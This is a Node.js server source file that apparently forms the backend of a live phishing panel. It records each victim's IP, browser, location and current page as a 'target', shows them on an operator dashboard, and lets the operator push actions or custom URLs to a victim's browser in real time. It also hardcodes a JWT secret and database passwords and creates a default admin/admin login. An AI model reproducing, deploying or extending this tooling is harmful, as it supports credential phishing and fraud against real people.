import express from 'express';
import { Server } from 'socket.io';
import http from 'http';
import pkg from 'pg';
import { v4 as uuidv4 } from 'uuid';
import cors from 'cors';
import jwt from 'jsonwebtoken';

const { Pool } = pkg;
const SECRET_KEY = 'NprVhfhyaZzUT7O9TSiEQyWXBFl1ZR4RM7oTl5S8yuSJT4LnO1T154Lc6X4UjtUG';

// Configure database connection
const pool = new Pool({
  user: 'atrium_user',
  host: 'localhost',
  database: 'atrium',
  password: 'atrium_pass',
  port: 5432,
});

// Initialize database tables
async function initializeDatabase() {
  try {
    // Create users table
    await pool.query(`
      CREATE TABLE IF NOT EXISTS users (
        id SERIAL PRIMARY KEY,
        username VARCHAR(255) UNIQUE NOT NULL,
        password VARCHAR(255) NOT NULL
      );
    `);

    // Create targets table
    await pool.query(`
      CREATE TABLE IF NOT EXISTS targets (
        id UUID PRIMARY KEY,
        ip VARCHAR(255),
        status VARCHAR(50),
        currentpage VARCHAR(255),
        browser VARCHAR(255),
        location VARCHAR(255),
        belongsto VARCHAR(255)
      );
    `);

    // Create default admin user if not exists
    const userCheck = await pool.query("SELECT * FROM users WHERE username = 'admin'");
    if (userCheck.rows.length === 0) {
      await pool.query(
        "INSERT INTO users (username, password) VALUES ('admin', 'admin')"
      );
      console.log('Default admin user created');
    }

    console.log('Database initialized');
  } catch (err) {
    console.error('Database initialization failed:', err);
  }
}

const app = express();
app.use(express.json());
app.use(cors());

// Login endpoint
app.post('/api/login', async (req, res) => {
  const { userName, passWord } = req.body;
  
  try {
    const result = await pool.query(
      'SELECT * FROM users WHERE username = $1 AND password = $2',
      [userName, passWord]
    );

    if (result.rows.length > 0) {
      const token = jwt.sign({ username: userName }, SECRET_KEY, { expiresIn: '1h' });
      return res.json({ token });
    }
    return res.status(401).json({ error: "Invalid credentials" });
  } catch (err) {
    console.error(err);
    res.status(500).send('Server error');
  }
});

// API endpoint to retrieve targets
app.get('/api/targets/:username', async (req, res) => {
  const { username } = req.params;
  try {
    const result = await pool.query('SELECT * FROM targets WHERE belongsto = $1', [username]);
    res.json(result.rows);
  } catch (err) {
    console.error(err);
    res.status(500).send('Server error');
  }
});

const server = http.createServer(app);
const io = new Server(server, {
  cors: {
    origin: "*",
    methods: ["GET", "POST"]
  }
});

const targetSockets = new Map();
const heartbeats = new Map();

setInterval(() => {
  const now = Date.now();
  for (const [targetID, lastBeat] of heartbeats.entries()) {
    if (now - lastBeat > 35000) {
      const targetEntry = targetSockets.get(targetID);
      if (targetEntry) {
        console.log(`Target ${targetID} timed out`);
        targetEntry.socket.disconnect();
        pool.query('UPDATE targets SET status = $1 WHERE id = $2', ['Offline', targetID])
          .catch(err => console.error('Error updating status:', err));
      }
    }
  }
}, 30000);

io.on('connection', (socket) => {
  console.log('A client connected');

  socket.on('joinDashboardRoom', ({ username }) => {
    socket.join(username);
    console.log(`Dashboard joined room: ${username}`);
  });

  socket.on('updateStatus', async ({ targetID, status, currentPage }) => {
    try {
      await pool.query(
        `UPDATE targets SET status = $1, currentpage = $2 WHERE id = $3`,
        [status, currentPage, targetID]
      );
      console.log(`Target ${targetID} updated: status=${status}, page=${currentPage}`);
      io.emit('targetUpdated', { targetID, status, currentPage });
    } catch (err) {
      console.error('Error updating target status:', err);
    }
  });

  socket.on('identify', async (data) => {
    const { 
      belongsto, 
      browser = 'UnknownBrowser', 
      location = 'Unknown Location', 
      currentPage = 'account_review' 
    } = data;

    const targetID = uuidv4();
    const start_page = "test";
    const ip = socket.handshake.headers['x-forwarded-for'] || socket.handshake.address || '0.0.0.0';

    try {
      await pool.query(
        `INSERT INTO targets (id, ip, status, currentpage, browser, location, belongsto)
         VALUES ($1, $2, 'Online', $3, $4, $5, $6)`,
        [targetID, ip, currentPage, browser, location, belongsto]
      );

      console.log(`Inserted new target: ID=${targetID}, belongsto=${belongsto}`);
      targetSockets.set(targetID, { socket, belongsto });
      heartbeats.set(targetID, Date.now());

      socket.emit('identified', { targetID, start_page });

      const newTargetData = {
        id: targetID,
        ip: ip,
        status: 'Online',
        currentpage: currentPage,
        browser: browser,
        location: location,
        belongsto: belongsto
      };
      io.to(belongsto).emit('targetAdded', newTargetData);

    } catch (err) {
      console.error('Error inserting target:', err);
    }
  });

  socket.on('sendActionToTarget', async ({ targetID, action, customUrl }) => {
    const targetEntry = targetSockets.get(targetID);
    if (targetEntry) {
      targetEntry.socket.emit('action', { action, customUrl });
      console.log(`Sent action "${action}" to target ${targetID}`);
    } else {
      console.log(`Target ${targetID} not found`);
    }
  });

  socket.on('heartbeat', ({ targetID }) => {
    if (targetSockets.has(targetID)) {
      heartbeats.set(targetID, Date.now());
    }
  });

  socket.on('disconnect', () => {
    console.log('Client disconnected');
    for (const [tid, data] of targetSockets.entries()) {
      if (data.socket === socket) {
        targetSockets.delete(tid);
        heartbeats.delete(tid);
        console.log(`Removed target ${tid}`);
        pool.query('UPDATE targets SET status = $1 WHERE id = $2', ['Offline', tid])
          .catch(err => console.error('Error updating status:', err));
        break;
      }
    }
  });
});

// Initialize database before starting server
initializeDatabase().then(() => {
  server.listen(3000, '0.0.0.0', () => {
    console.log('Server running on port 3000');
  });
});
